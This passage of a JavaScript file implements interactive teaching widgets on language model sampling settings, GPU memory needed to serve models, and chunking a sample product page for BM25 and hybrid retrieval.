        '<button type="button" class="play-btn ghost sm" data-preset="0,0,1,0">Greedy</button>' +
        '<button type="button" class="play-btn ghost sm" data-preset="0.7,0,0.9,0">Focused (T 0.7, top-p 0.9)</button>' +
        '<button type="button" class="play-btn ghost sm" data-preset="1,0,1,0">Plain sampling (T 1)</button>' +
        '<button type="button" class="play-btn ghost sm" data-preset="1.5,0,1,0.1">Creative (T 1.5, min-p 0.1)</button>' +
      '</div>' +
      '<div class="pg-ai-scroll"><table class="play-table pg-ai-t pg-ai-samp"><thead><tr><th>Token</th><th>Logit</th><th>At T = 1</th><th>After temperature</th><th>Final probability</th><th>Drawn</th></tr></thead><tbody data-o="rows"></tbody></table></div>' +
      '<p class="pg-ai-eq" data-o="ent"></p>' +
      '<div class="play-row wrap">' + aiBtn('s1', 'Sample 1') + aiBtn('s20', 'Sample 20', 1) + aiBtn('s100', 'Sample 100', 1) + aiBtn('clear', 'Clear', 1) + '</div>' +
      '<p class="pg-ai-runs" data-o="runs"></p>' +
      '<p class="play-result" data-o="say" aria-live="polite"></p>' +
      '<p class="play-msg">A language model ends every step with a score (logit) for every token in its vocabulary, about 128,000 of them for Llama 3; this shows 15 made-up candidates and ignores the rest. Softmax turns logits divided by the temperature into probabilities: below 1 sharpens the distribution, above 1 flattens it, and 0 means always take the top token (greedy). Top-k keeps the k most likely tokens, top-p keeps the smallest set whose probabilities add up to p, and min-p drops tokens less likely than min-p times the top token\'s probability. The survivors are rescaled to add up to 100% and one is drawn at random. They are applied here in that order; serving engines differ slightly in order and defaults. Changing a setting clears the tally.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); }, tally = [], runs = [], drawn = 0, D;
    function settings() { return { T: parseFloat(f('temp').value), k: parseInt(f('k').value, 10) || 0, p: parseFloat(f('p').value), m: parseFloat(f('minp').value) }; }
    function run() {
      var s = settings();
      D = aiFilter(AI_NEXT.map(function (x) { return x[1]; }), s.T, s.k, s.p, s.m);
      $('[data-o=temp-v]', box).textContent = s.T === 0 ? '0 (greedy)' : aiN(s.T, 2);
      $('[data-o=p-v]', box).textContent = s.p >= 1 ? '1 (off)' : aiN(s.p, 2);
      $('[data-o=minp-v]', box).textContent = s.m <= 0 ? '0 (off)' : aiN(s.m, 2);
      var max = Math.max.apply(null, D.final.concat(D.temp));
      $('[data-o=rows]', box).innerHTML = D.order.map(function (i) {
        var tok = AI_NEXT[i][0], out = !D.keep[i];
        return '<tr class="' + (out ? 'is-out' : '') + '"><td><code>' + aiTokHtml(tok) + '</code></td><td>' + aiN(AI_NEXT[i][1], 1) + '</td><td>' + aiPct(base[i]) + '</td><td>' + aiPct(D.temp[i]) +
          (D.cum[i] != null ? ' <small>(cumulative ' + aiPct(D.cum[i], 0) + ')</small>' : '') + '</td>' +
          '<td><span class="pg-ai-wbar"><b style="width:' + (D.final[i] / max * 100).toFixed(1) + '%"></b></span> ' + (out ? '<span class="pg-ai-why">removed by ' + D.why[i] + '</span>' : aiPct(D.final[i])) + '</td>' +
          '<td>' + (tally[i] ? tally[i] + (drawn ? ' <small>(' + aiPct(tally[i] / drawn, 0) + ')</small>' : '') : '') + '</td></tr>';
      }).join('');
      var kept = D.keep.filter(Boolean).length, H = aiEntropy(D.final);
      $('[data-o=ent]', box).textContent = kept + ' of ' + AI_NEXT.length + ' tokens can be drawn. Entropy ' + aiN(H, 2) + ' bits, like choosing evenly among ' + aiN(Math.pow(2, H), 1) + ' tokens.';
      var top = D.order[0], msg = [];
      if (s.T === 0) msg.push('Temperature 0 is greedy decoding: \u201c' + AI_NEXT[top][0].trim() + '\u201d every time, so every reply to the same prompt is identical.');
      else if (Math.abs(s.T - 1) > 0.001) msg.push('Temperature ' + aiN(s.T, 2) + ' divides every logit by ' + aiN(s.T, 2) + ', which ' + (s.T < 1 ? 'stretches the gaps: \u201c' : 'shrinks the gaps: \u201c') + AI_NEXT[top][0].trim() + '\u201d goes from ' + aiPct(base[top], 0) + ' to ' + aiPct(D.temp[top], 0) + '.');
      else msg.push('Temperature 1 leaves the model\'s probabilities as they are.');
      var by = function (w) { return D.why.filter(function (x) { return x === w; }).length; };
      if (s.k > 0 && by('top-k')) msg.push('Top-k ' + s.k + ' removed ' + by('top-k') + '.');
      if (s.p < 1 && by('top-p')) msg.push('Top-p ' + aiN(s.p, 2) + ' kept the most likely tokens until they added up to ' + aiN(s.p, 2) + ' and removed ' + by('top-p') + ' more.');
      if (s.m > 0 && by('min-p')) msg.push('Min-p ' + aiN(s.m, 2) + ' removed ' + by('min-p') + ' below ' + aiPct(s.m * D.temp[top], 1) + ' (' + aiN(s.m, 2) + ' \u00d7 the top token).');
      if (kept > 1 && kept < AI_NEXT.length) msg.push('The ' + kept + ' survivors are rescaled to add up to 100%.');
      if (drawn) {
        var most = 0; tally.forEach(function (c, i) { if ((c || 0) > (tally[most] || 0)) most = i; });
        msg.push('So far ' + drawn + ' draw' + (drawn === 1 ? '' : 's') + ' gave ' + (function (d) { return d === 1 ? '1 token' : d + ' different tokens'; })(tally.filter(Boolean).length) + '; \u201c' + AI_NEXT[most][0].trim() + '\u201d came up ' + tally[most] + ' times (' + aiPct(tally[most] / drawn, 0) + ', expected ' + aiPct(D.final[most], 0) + ' with these settings).');
      }
      $('[data-o=say]', box).textContent = msg.join(' ');
    }
    function sample(n) {
      for (var i = 0; i < n; i++) {
        var j = aiDraw(D.final, Math.random());
        tally[j] = (tally[j] || 0) + 1; drawn++;
        runs.push(j);
      }
      runs = runs.slice(-12);
      var last = runs[runs.length - 1];
      $('[data-o=last]', box).innerHTML = '<mark>' + esc(AI_NEXT[last][0].trim()) + '</mark>';
      $('[data-o=runs]', box).innerHTML = '<span class="play-hint">Last draws:</span> ' + runs.map(function (j) { return '<span class="pg-ai-pill">' + esc(AI_NEXT[j][0].trim()) + '</span>'; }).join(' ');
      run();
    }
    function clear() { tally = []; runs = []; drawn = 0; $('[data-o=last]', box).textContent = '\u2026'; $('[data-o=runs]', box).innerHTML = ''; }
    function changed() { if (drawn) clear(); run(); }
    ['temp', 'p', 'minp'].forEach(function (n) { f(n).addEventListener('input', changed); });
    f('k').addEventListener('change', changed);
    $('[data-a=s1]', box).addEventListener('click', function () { sample(1); });
    $('[data-a=s20]', box).addEventListener('click', function () { sample(20); });
    $('[data-a=s100]', box).addEventListener('click', function () { sample(100); });
    $('[data-a=clear]', box).addEventListener('click', function () { clear(); run(); });
    $all('[data-preset]', box).forEach(function (b) {
      b.addEventListener('click', function () {
        var v = b.getAttribute('data-preset').split(',');
        f('temp').value = v[0]; f('k').value = v[1]; f('p').value = v[2]; f('minp').value = v[3];
        clear(); run();
      });
    });
    run();
  };

  /* vram: memory needed to serve a model (weights, KV cache, overhead) */
  var AI_MODELS = { // published configurations: parameters (billions), layers, KV heads, head dimension
    'llama-1b': { name: 'Llama 3.2 1B', p: 1.23, layers: 16, kv: 8, hd: 64 },
    'llama-8b': { name: 'Llama 3.1 8B', p: 8.03, layers: 32, kv: 8, hd: 128 },
    'llama-70b': { name: 'Llama 3.1 or 3.3 70B', p: 70.6, layers: 80, kv: 8, hd: 128 },
    'llama-405b': { name: 'Llama 3.1 405B', p: 405, layers: 126, kv: 8, hd: 128 },
    'mixtral': { name: 'Mixtral 8x7B (MoE)', p: 46.7, active: 12.9, layers: 32, kv: 8, hd: 128 },
    'qwen-30b': { name: 'Qwen3-30B-A3B (MoE)', p: 30.5, active: 3.3, layers: 48, kv: 4, hd: 128 },
    'qwen-235b': { name: 'Qwen3-235B-A22B (MoE)', p: 235, active: 22, layers: 94, kv: 4, hd: 128 }
  };
  var AI_GPUS = [ // [name, usable GB, how many can share one model, short name]
    ['Consumer GPU, 24 GB', 24, 2, 'a 24 GB consumer GPU'], ['NVIDIA H100, 80 GB', 80, 8, 'an H100'],
    ['Mac with 128 GB unified memory (about 96 GB usable by the GPU by default)', 96, 1, 'a 128 GB Mac'],
    ['NVIDIA H200, 141 GB', 141, 8, 'an H200'], ['NVIDIA B200, 192 GB', 192, 8, 'a B200'], ['NVIDIA B300, 288 GB', 288, 8, 'a B300']
  ];
  var AI_OVER = { share: 0.1, fixed: 1e9 }; // the overhead assumption: 10% of weights and KV cache, plus 1 GB
  function aiVram(m, wBytes, kvBytes, ctx, seqs) { // all results in bytes
    var weights = m.p * 1e9 * wBytes, perTok = 2 * m.layers * m.kv * m.hd * kvBytes, kv = perTok * ctx * seqs, over = AI_OVER.share * (weights + kv) + AI_OVER.fixed;
    return { weights: weights, perTok: perTok, perSeq: perTok * ctx, kv: kv, over: over, total: weights + kv + over };
  }
  function aiFit(r, gb, maxN) { // GPUs needed, rounded up to 1, 2, 4 or 8 for tensor parallelism
    var need = r.total / (gb * 1e9), n = 1;
    while (n < need && n < maxN) n *= 2;
    if (n < need) return { n: 0, need: Math.ceil(need) };
    var room = Math.floor(((n * gb * 1e9 - AI_OVER.fixed) / (1 + AI_OVER.share) - r.weights) / r.perSeq);
    return { n: n, fill: r.total / (n * gb * 1e9), room: room };
  }
  function aiGB(b) { var g = b / 1e9; return (g >= 100 ? aiN(g, 0) : g >= 10 ? aiN(g, 1) : aiN(g, 2)) + ' GB'; }
  PLAY.vram = function (box) {
    var ALIAS = { '1b': 'llama-1b', '8b': 'llama-8b', '70b': 'llama-70b', '405b': 'llama-405b', moe: 'mixtral' };
    var p0 = opt(box, 'preset', 'llama-8b'); p0 = ALIAS[p0] || p0; if (!AI_MODELS[p0]) p0 = 'llama-8b';
    var CTX = [1024, 2048, 4096, 8192, 16384, 32768, 65536, 131072];
    function num(name, label, min, step) { return '<label class="play-mini">' + label + ' <input class="play-input num" type="number" data-f="' + name + '" min="' + min + '" step="' + step + '"></label>'; }
    frame(box, 'How much GPU memory does serving a model need?', '' +
      '<div class="play-row wrap">' +
        aiSelect('model', 'Model', Object.keys(AI_MODELS).map(function (k) { return [k, AI_MODELS[k].name]; }).concat([['custom', 'Custom']]), p0) +
        aiSelect('wp', 'Weights', [['2', 'FP16 / BF16 (2 bytes)'], ['1', 'FP8 or INT8 (1 byte)'], ['0.5', 'INT4 or FP4 (half a byte)']], opt(box, 'weights', '2')) +
        aiSelect('kp', 'KV cache', [['2', 'FP16 / BF16 (2 bytes)'], ['1', 'FP8 (1 byte)']], '2') +
        aiSelect('ctx', 'Context per sequence', CTX.map(function (c) { return [c, (c / 1024) + 'K tokens (' + aiInt(c) + ')']; }), opt(box, 'context', '8192')) +
        aiSelect('seq', 'Concurrent sequences', [1, 2, 4, 8, 16, 32, 64, 128, 256].map(function (n) { return [n, String(n)]; }), opt(box, 'sequences', '1')) +
      '</div>' +
      '<div class="sd-grid">' + num('p', 'Parameters (billions)', 0.1, 0.1) + num('layers', 'Layers', 1, 1) + num('kv', 'KV heads', 1, 1) + num('hd', 'Head dimension', 16, 8) + '</div>' +
      '<div class="pg-ai-stack" data-o="stack" role="img"></div>' +
      '<p class="pg-ai-legend"><span><i class="pg-ai-sw w"></i>weights</span><span><i class="pg-ai-sw k"></i>KV cache</span><span><i class="pg-ai-sw o"></i>overhead (assumed)</span></p>' +
      '<div class="pg-ai-scroll"><table class="play-table sd-calc"><thead><tr><th>Part</th><th>Memory</th><th>How</th></tr></thead><tbody data-o="rows"></tbody></table></div>' +
      '<p class="play-label">Where it fits</p>' +
      '<div class="pg-ai-scroll"><table class="play-table pg-ai-t pg-ai-gpus"><thead><tr><th>Hardware</th><th>Fits?</th><th>How full</th></tr></thead><tbody data-o="gpus"></tbody></table></div>' +
      '<p class="play-result" data-o="say" aria-live="polite"></p>' +
      '<p class="play-msg">Weights = parameters \u00d7 bytes per parameter. The KV cache stores a key and a value vector for every token of every sequence in every layer: 2 \u00d7 layers \u00d7 KV heads \u00d7 head dimension \u00d7 bytes, per token. Overhead is <strong>an assumption here</strong> (10% of weights and KV cache, plus 1 GB) for activations, the CUDA context and fragmentation; real engines differ, and vLLM, for example, takes 90% of the GPU by default and fills what is left after the weights with KV cache blocks. GB means 10<sup>9</sup> bytes, and usable memory is a little below each card\'s label. Several GPUs are counted as 1, 2, 4 or 8 because tensor parallelism splits a model in powers of two; the 24 GB card is allowed two. The model numbers are from the published configurations; parameter counts are rounded.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    function fill(k) { var m = AI_MODELS[k]; if (!m) return; f('p').value = m.p; f('layers').value = m.layers; f('kv').value = m.kv; f('hd').value = m.hd; }
    function model() {
      var k = f('model').value, m = AI_MODELS[k] || {};
      function v(n, d) { var x = parseFloat(f(n).value); return isFinite(x) && x > 0 ? x : d; }
      return { name: k === 'custom' ? 'Your model' : m.name, p: v('p', 8), layers: Math.round(v('layers', 32)), kv: Math.round(v('kv', 8)), hd: Math.round(v('hd', 128)), active: k === 'custom' ? 0 : m.active };
    }
    function run() {
      var m = model(), wb = parseFloat(f('wp').value), kb = parseFloat(f('kp').value), ctx = parseInt(f('ctx').value, 10), seqs = parseInt(f('seq').value, 10);
      var r = aiVram(m, wb, kb, ctx, seqs), scale = Math.max(r.total, 1);
      var st = $('[data-o=stack]', box);
      st.innerHTML = [['w', r.weights], ['k', r.kv], ['o', r.over]].map(function (p) { return '<span class="' + p[0] + '" style="width:' + (p[1] / scale * 100).toFixed(2) + '%"></span>'; }).join('') + '<strong>' + aiGB(r.total) + '</strong>';
      st.setAttribute('aria-label', 'Total ' + aiGB(r.total) + ': weights ' + aiGB(r.weights) + ', KV cache ' + aiGB(r.kv) + ', overhead ' + aiGB(r.over));
      var wName = { 2: '2 bytes', 1: '1 byte', 0.5: 'half a byte' };
      $('[data-o=rows]', box).innerHTML = [
        ['Weights', aiGB(r.weights), aiN(m.p, m.p < 10 ? 2 : 1) + ' billion parameters \u00d7 ' + wName[wb] + (m.active ? '; all ' + m.p + ' billion must be loaded even though only ' + m.active + ' billion are active for each token' : '')],
        ['KV cache per token', aiInt(r.perTok) + ' bytes', '2 (key and value) \u00d7 ' + m.layers + ' layers \u00d7 ' + m.kv + ' KV heads \u00d7 ' + m.hd + ' dimensions \u00d7 ' + wName[kb] + (r.perTok >= 1024 ? ' = ' + aiN(r.perTok / 1024, 0) + ' KiB' : '')],
        ['KV cache per sequence', aiGB(r.perSeq), 'per token \u00d7 ' + aiInt(ctx) + ' tokens'],
        ['KV cache in total', aiGB(r.kv), 'per sequence \u00d7 ' + seqs + ' concurrent sequence' + (seqs === 1 ? '' : 's')],
        ['Overhead (assumed)', aiGB(r.over), '10% of weights and KV cache, plus 1 GB'],
        ['Total', '<strong>' + aiGB(r.total) + '</strong>', 'weights + KV cache + overhead']
      ].map(function (x) { return '<tr><td>' + x[0] + '</td><td>' + x[1] + '</td><td>' + x[2] + '</td></tr>'; }).join('');
      var fits = [];
      $('[data-o=gpus]', box).innerHTML = AI_GPUS.map(function (g) {
        var q = aiFit(r, g[1], g[2]), txt, cls;
        if (q.n === 1) { txt = 'Yes, on one'; cls = 'ok'; fits.push(g[3]); }
        else if (q.n) { txt = 'On ' + q.n + ' together'; cls = 'mid'; }
        else { txt = g[2] === 1 ? 'No' : 'No, needs about ' + q.need + (g[2] >= 8 ? ' (several servers)' : ''); cls = 'bad'; }
        var bar = q.n ? '<span class="pg-ai-fill ' + cls + '"><b style="width:' + Math.min(100, q.fill * 100).toFixed(1) + '%"></b></span> ' + aiPct(q.fill, 0) + (q.room > seqs ? ' <small>(room for about ' + aiInt(q.room) + ' sequences at this length)</small>' : '') : '<span class="pg-ai-fill bad"><b style="width:100%"></b></span> over';
        return '<tr class="' + cls + '"><td>' + esc(g[0]) + '</td><td>' + txt + '</td><td>' + bar + '</td></tr>';
      }).join('');
      var msg = m.name + ' with ' + { 2: '16-bit', 1: '8-bit', 0.5: '4-bit' }[wb] + ' weights needs ' + aiGB(r.weights) + ' for the weights alone. ';
      msg += 'Each token of context costs ' + (r.perTok >= 1024 * 1024 ? aiN(r.perTok / 1048576, 2) + ' MiB' : aiN(r.perTok / 1024, 0) + ' KiB') + ' of KV cache, so ' + seqs + ' \u00d7 ' + aiInt(ctx) + ' tokens add ' + aiGB(r.kv) + ' (' + (r.kv / r.total < 0.01 ? 'under 1%' : aiPct(r.kv / r.total, 0)) + ' of the total ' + aiGB(r.total) + '). ';
      if (r.kv > r.weights) msg += 'The KV cache is now bigger than the model: long contexts and many users are what fill GPUs. ';
      if (m.active) msg += 'Mixture of experts saves compute, not memory: every expert must be loaded. ';
      msg += fits.length ? 'The smallest single device that holds it is ' + fits[0] + '.' : 'No single device listed can hold it: use lower precision, a shorter context, fewer sequences, or several GPUs.';
      $('[data-o=say]', box).textContent = msg;
    }
    f('model').addEventListener('change', function () { if (f('model').value !== 'custom') fill(f('model').value); run(); });
    ['p', 'layers', 'kv', 'hd'].forEach(function (n) { f(n).addEventListener('input', debounce(function () { f('model').value = 'custom'; run(); }, 150)); });
    ['wp', 'kp', 'ctx', 'seq'].forEach(function (n) { f(n).addEventListener('change', run); });
    fill(p0); run();
  };

  /* chunking: split a document for retrieval, then search it with BM25, a toy semantic score and RRF */
  var AI_DOC = '# Ridgeline WP trail running shoe\n\n' +
    '## Overview\n\nThe Ridgeline WP is a waterproof trail running shoe for wet, rocky and muddy routes. A breathable membrane keeps your feet dry in rain and puddles, and the sticky rubber sole grips on slippery rock.\n\n' +
    'It weighs 310 grams per shoe in a men\'s UK 9, with a 6 mm drop and a rock plate under the forefoot.\n\n' +
    '## Specifications\n\n- Upper: recycled mesh with a waterproof membrane\n- Sole: sticky rubber with 5 mm lugs\n- Weight: 310 g (men\'s UK 9), 265 g (women\'s UK 5)\n- Drop: 6 mm (heel 30 mm, forefoot 24 mm)\n- Sizes: UK 3 to 13, in regular and wide fits\n\n' +
    '## Sizing and fit\n\nThe Ridgeline fits snug through the midfoot and the toe box. Most customers find it runs small, so we suggest ordering half a size up. If you have wide feet, choose the wide fit.\n\n' +
    '## Care\n\nBrush off dried mud and rinse the shoes with cold water. Do not put them in a washing machine or a tumble dryer. Stuff them with newspaper and let them dry away from radiators.\n\n' +
    '## Delivery and returns\n\nDelivery is free on orders over a small minimum. You can return unworn shoes within 30 days for a full refund or an exchange.\n\n' +
    '## Reviews\n\n' +
    '### Great grip, a bit tight (4 stars)\n\nBrilliant traction on wet rocks and mud. They felt tight at first, so I swapped them for half a size bigger and now they are perfect.\n\n' +
    '### Dry feet all winter (5 stars)\n\nI ran through streams and heavy rain and my socks stayed dry. The cushioning is firm but comfortable on long runs.\n\n' +
    '### Not for wide feet (2 stars)\n\nThe toe box is narrow and pinched my little toes after an hour. I returned them for a refund.\n';
  var AI_STOP = Object.create(null);
  'a about after all an and any are as at be been but by can could do does did for from get got had has have how i if in into is it its me my no now of on or our so than that the their them then there these they this to too up us was we were what when where which who will with would you your'.split(' ').forEach(function (w) { AI_STOP[w] = 1; });
  function aiStem(w) { // a crude plural stemmer: shoes -> shoe, lugs -> lug, boxes -> box
    if (w.length > 4 && /ies$/.test(w)) return w.slice(0, -3) + 'y';
    if (/(ss|us|is)$/.test(w)) return w;
    if (w.length > 4 && /(x|z|ch|sh)es$/.test(w)) return w.slice(0, -2);
    if (w.length > 3 && /s$/.test(w)) return w.slice(0, -1);
    return w;
  }
  function aiTerms(text) { return (String(text).toLowerCase().replace(/'s\b/g, '').match(/[a-z0-9]+/g) || []).filter(function (w) { return !AI_STOP[w]; }).map(aiStem); }
  var AI_SYN = Object.create(null); // a tiny synonym table: each word maps to a concept
  [['small', 'small tight snug narrow pinched pinch smaller little'], ['big', 'big bigger large larger roomy wide loose'],
    ['size', 'size sizing fit fits fitting'], ['wet', 'waterproof water wet rain dry puddles streams membrane leak'],
    ['grip', 'grip grips traction lugs slippery slip rubber sole'], ['comfort', 'comfortable comfort cushioning cushioned soft firm'],
    ['refund', 'return returns returned refund exchange swap swapped money'], ['weight', 'weight weigh weighs heavy light grams g'],
    ['clean', 'clean wash washing rinse brush mud muddy care dirty'], ['delivery', 'delivery deliver shipping ship arrive post'],
    ['foot', 'foot feet toe toes midfoot heel forefoot'], ['cold', 'winter cold warm snow']
  ].forEach(function (g) { g[1].split(' ').forEach(function (w) { AI_SYN[aiStem(w)] = g[0]; }); });
  function aiConcepts(terms) { var v = Object.create(null); terms.forEach(function (t) { var k = AI_SYN[t] || t; v[k] = (v[k] || 0) + 1; }); return v; }
  function aiCosine(a, b) {
    var dot = 0, na = 0, nb = 0, k;
    for (k in a) { na += a[k] * a[k]; if (b[k]) dot += a[k] * b[k]; }
    for (k in b) nb += b[k] * b[k];
    return na && nb ? dot / Math.sqrt(na * nb) : 0;
  }
  function aiBm25(docs, query, k1, b) { // docs and query are arrays of terms; returns score and per-term parts
    var N = docs.length, avg = docs.reduce(function (s, d) { return s + d.length; }, 0) / Math.max(1, N), df = Object.create(null), q = [];
    docs.forEach(function (d) { var seen = Object.create(null); d.forEach(function (t) { if (!seen[t]) { seen[t] = 1; df[t] = (df[t] || 0) + 1; } }); });
    query.forEach(function (t) { if (q.indexOf(t) < 0) q.push(t); });
    return docs.map(function (d) {
      var tf = Object.create(null), parts = [], score = 0;
      d.forEach(function (t) { tf[t] = (tf[t] || 0) + 1; });
      q.forEach(function (t) {
        if (!tf[t]) return;
        var idf = Math.log(1 + (N - df[t] + 0.5) / (df[t] + 0.5)), s = idf * tf[t] * (k1 + 1) / (tf[t] + k1 * (1 - b + b * d.length / (avg || 1)));
        parts.push([t, s]); score += s;
      });
      return { score: score, parts: parts };
    });
  }
  function aiRrf(lists, k) { // reciprocal rank fusion of ranked lists of ids
    var s = Object.create(null), from = Object.create(null);
    lists.forEach(function (l, li) { l.forEach(function (d, r) { s[d] = (s[d] || 0) + 1 / (k + r + 1); (from[d] = from[d] || [])[li] = r + 1; }); });
    return Object.keys(s).map(Number).sort(function (a, b) { return s[b] - s[a] || a - b; }).map(function (d) { return { d: d, s: s[d], ranks: from[d] }; });
  }
  function aiChunkChars(text, size, overlap) {
    var out = [], step = Math.max(1, size - overlap);
    for (var s = 0; s < text.length; s += step) { var e = Math.min(text.length, s + size); out.push({ s: s, e: e }); if (e >= text.length) break; }
    return out;
  }
  function aiChunkWords(text, size, overlap) {
    var w = [], re = /\S+/g, m, out = [], step = Math.max(1, size - overlap);
    while ((m = re.exec(text))) w.push([m.index, m.index + m[0].length]);
    for (var i = 0; i < w.length; i += step) { var j = Math.min(w.length, i + size); out.push({ s: w[i][0], e: w[j - 1][1] }); if (j >= w.length) break; }
    return out;
  }
  var AI_SEPS = [/\n[ \t]*\n\s*/g, /\n\s*/g, /[.!?]["')\]]?\s+/g, /\s+/g]; // paragraph, line, sentence, word
  function aiSplit(text, s, e, size, level) { // spans no longer than size, splitting at the coarsest separator that works
    if (e - s <= size) return e > s ? [{ s: s, e: e }] : [];
    if (level >= AI_SEPS.length) { var hard = []; for (var p = s; p < e; p += size) hard.push({ s: p, e: Math.min(e, p + size) }); return hard; }
    var re = new RegExp(AI_SEPS[level].source, 'g'), sub = text.slice(s, e), parts = [], last = 0, m;
    while ((m = re.exec(sub))) {
      var kl = level === 2 ? m[0].length - /\s*$/.exec(m[0])[0].length : 0;
      if (m.index + kl > last) parts.push([last, m.index + kl]);
      last = m.index + m[0].length;
    }
    if (last < sub.length) parts.push([last, sub.length]);
    if (parts.length <= 1) return aiSplit(text, s, e, size, level + 1);
    var out = [];
    parts.forEach(function (q) { out = out.concat(aiSplit(text, s + q[0], s + q[1], size, level + 1)); });
    return out;
  }
  function aiPack(pieces, size, overlap) { // join neighbouring pieces up to size, repeating trailing pieces up to overlap
    var out = [], cur = [];
    pieces.forEach(function (p) {
      if (cur.length && p.e - cur[0].s > size) {
        out.push({ s: cur[0].s, e: cur[cur.length - 1].e });
        var keep = [];
        for (var i = cur.length - 1; i >= 0; i--) { if (cur[cur.length - 1].e - cur[i].s <= overlap && p.e - cur[i].s <= size) keep.unshift(cur[i]); else break; }
        cur = keep;
      }
      cur.push(p);
    });
    if (cur.length) out.push({ s: cur[0].s, e: cur[cur.length - 1].e });
    return out;
  }
  function aiChunkRecursive(text, size, overlap) { return aiPack(aiSplit(text, 0, text.replace(/\s+$/, '').length, size, 0), size, overlap); }
  function aiChunkHeadings(text, size, overlap) { // one chunk per section, each carrying its heading path
    var heads = [], re = /^(#{1,6})[ \t]+(.*)$/gm, m, out = [], trail = [];
    while ((m = re.exec(text))) heads.push({ s: m.index, level: m[1].length, title: m[2].trim(), body: m.index + m[0].length });
    if (!heads.length || heads[0].s > 0) heads.unshift({ s: 0, level: 0, title: '', body: 0 });
    heads.forEach(function (h, i) {
      var e = i + 1 < heads.length ? heads[i + 1].s : text.length;
      trail = trail.filter(function (t) { return t.level < h.level; });
      if (h.level) trail.push(h);
      if (!text.slice(h.body, e).trim()) return;
      while (e > h.s && /\s/.test(text.charAt(e - 1))) e--;
      var path = trail.map(function (t) { return t.title; }).join(' \u203a ');
      var parts = e - h.s <= size ? [{ s: h.s, e: e }] : aiPack(aiSplit(text, h.s, e, size, 0), size, overlap);
      parts.forEach(function (c) { c.path = path; out.push(c); });
    });
    return out;
  }
  PLAY.chunking = function (box) {
    var STRATS = [['chars', 'Fixed size, characters'], ['words', 'Fixed size, words'], ['recursive', 'Recursive (paragraph, then sentence)'], ['heading', 'By heading']];
    var s0 = opt(box, 'strategy', 'chars'); if (!STRATS.some(function (x) { return x[0] === s0; })) s0 = 'chars';
    var QS = ['do they run small?', 'are they waterproof?', 'how do I clean them?', 'can I get a refund?', 'how heavy are they?'];
    frame(box, 'Chunking a document for retrieval', '' +
      '<label class="play-mini">Document (edit it or paste your own) <textarea class="play-input pg-ai-src" rows="6" data-f="doc"></textarea></label>' +
      '<div class="play-row wrap">' + aiBtn('sample', 'Restore the sample', 1) + '</div>' +
      '<div class="play-row wrap">' +
        aiSelect('strat', 'Strategy', STRATS, s0) +
        aiRange('size', 'Chunk size', 100, 1500, 50, 300) +
        aiRange('ov', 'Overlap', 0, 50, 5, 10) +
      '</div>' +
      '<p class="pg-ai-eq" data-o="stats"></p>' +
      '<div class="pg-ai-two wide">' +
        '<div><p class="play-label">The document, chunk by chunk <span class="play-hint">(alternating colours; overlaps in yellow; outlined: the top hybrid result)</span></p><div class="pg-ai-doc" data-o="doc"></div></div>' +
        '<div><p class="play-label">Chunks</p><ol class="pg-ai-clist" data-o="list"></ol></div>' +
      '</div>' +
      '<p class="play-label">Search the chunks</p>' +
      '<div class="play-row wrap"><label class="play-mini grow">Query <input class="play-input" data-f="q" maxlength="200"></label></div>' +
      '<div class="db-presets">' + QS.map(function (q) { return '<button type="button" class="play-btn ghost sm" data-q="' + esc(q) + '">' + esc(q) + '</button>'; }).join('') + '</div>' +
      '<div class="play-cols three" data-o="res"></div>' +
      '<p class="play-result" data-o="say" aria-live="polite"></p>' +
      '<p class="play-msg">Fixed-size chunking cuts every N characters or words, wherever that falls; recursive chunking splits at paragraphs first and only falls back to lines, sentences and words for pieces that are still too big, then packs neighbours together up to the size; heading chunking keeps each section whole and adds its heading path to the text that is searched. Overlap repeats the end of one chunk at the start of the next so a fact cut in two still appears whole somewhere. <strong>What is simplified:</strong> sizes are characters or words, not model tokens (tokens are estimated as characters \u00f7 4); BM25 is the standard formula (k1 = 1.2, b = 0.75) over just these chunks, with lower-casing, a stop-word list and a crude plural stemmer; the \u201csemantic\u201d score is not an embedding model but word overlap after mapping words through a hand-written table of about 80 words in a dozen groups of synonyms, which only hints at how embeddings match meaning rather than spelling; reciprocal rank fusion uses k = 60 as is common.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); }, sizes = { chars: 300, words: 50 }, chunks = [], text = '';
    function unit() { return f('strat').value === 'words' ? 'words' : 'chars'; }
    function setSlider() {
      var u = unit(), el = f('size');
      if (u === 'words') { el.min = 20; el.max = 250; el.step = 5; } else { el.min = 100; el.max = 1500; el.step = 50; }
      el.value = sizes[u];
    }
    function chunk() {
      text = f('doc').value.replace(/\r\n?/g, '\n');
      var st = f('strat').value, size = parseInt(f('size').value, 10), ov = Math.round(size * (parseInt(f('ov').value, 10) || 0) / 100);
      sizes[unit()] = size;
      $('[data-o=size-v]', box).textContent = size + (unit() === 'words' ? ' words' : ' chars');
      $('[data-o=ov-v]', box).textContent = f('ov').value + '% = ' + ov + (unit() === 'words' ? ' words' : ' chars');
      chunks = st === 'words' ? aiChunkWords(text, size, ov) : st === 'recursive' ? aiChunkRecursive(text, size, ov) : st === 'heading' ? aiChunkHeadings(text, size, ov) : aiChunkChars(text, size, ov);
      chunks.forEach(function (c, i) {
        c.i = i; c.text = text.slice(c.s, c.e);
        c.terms = aiTerms((c.path ? c.path + '\n' : '') + c.text);
        c.words = (c.text.match(/\S+/g) || []).length;
      });
      var lens = chunks.map(function (c) { return c.e - c.s; }), covered = lens.reduce(function (a, b) { return a + b; }, 0), useful = text.replace(/\s+$/, '').length;
      var cut = chunks.filter(function (c) { return (c.s > 0 && /\w/.test(text.charAt(c.s - 1)) && /\w/.test(text.charAt(c.s))) || (c.e < text.length && /\w/.test(text.charAt(c.e - 1)) && /\w/.test(text.charAt(c.e))); }).length;
      $('[data-o=stats]', box).textContent = chunks.length ? chunks.length + ' chunks, ' + aiInt(Math.round(covered / chunks.length)) + ' characters on average (shortest ' + Math.min.apply(null, lens) + ', longest ' + Math.max.apply(null, lens) + '). ' +
        (covered > useful ? 'Overlap repeats ' + aiPct((covered - useful) / Math.max(1, useful), 0) + ' of the text. ' : '') + (cut ? cut + ' chunk' + (cut === 1 ? '' : 's') + ' start or end in the middle of a word.' : 'No chunk cuts a word in half.') : 'The document is empty.';
      search();
    }
    function search() {
      var q = f('q').value, qt = aiTerms(q), res = $('[data-o=res]', box), say = $('[data-o=say]', box), hits = [];
      var bm = aiBm25(chunks.map(function (c) { return c.terms; }), qt, 1.2, 0.75), qc = aiConcepts(qt);
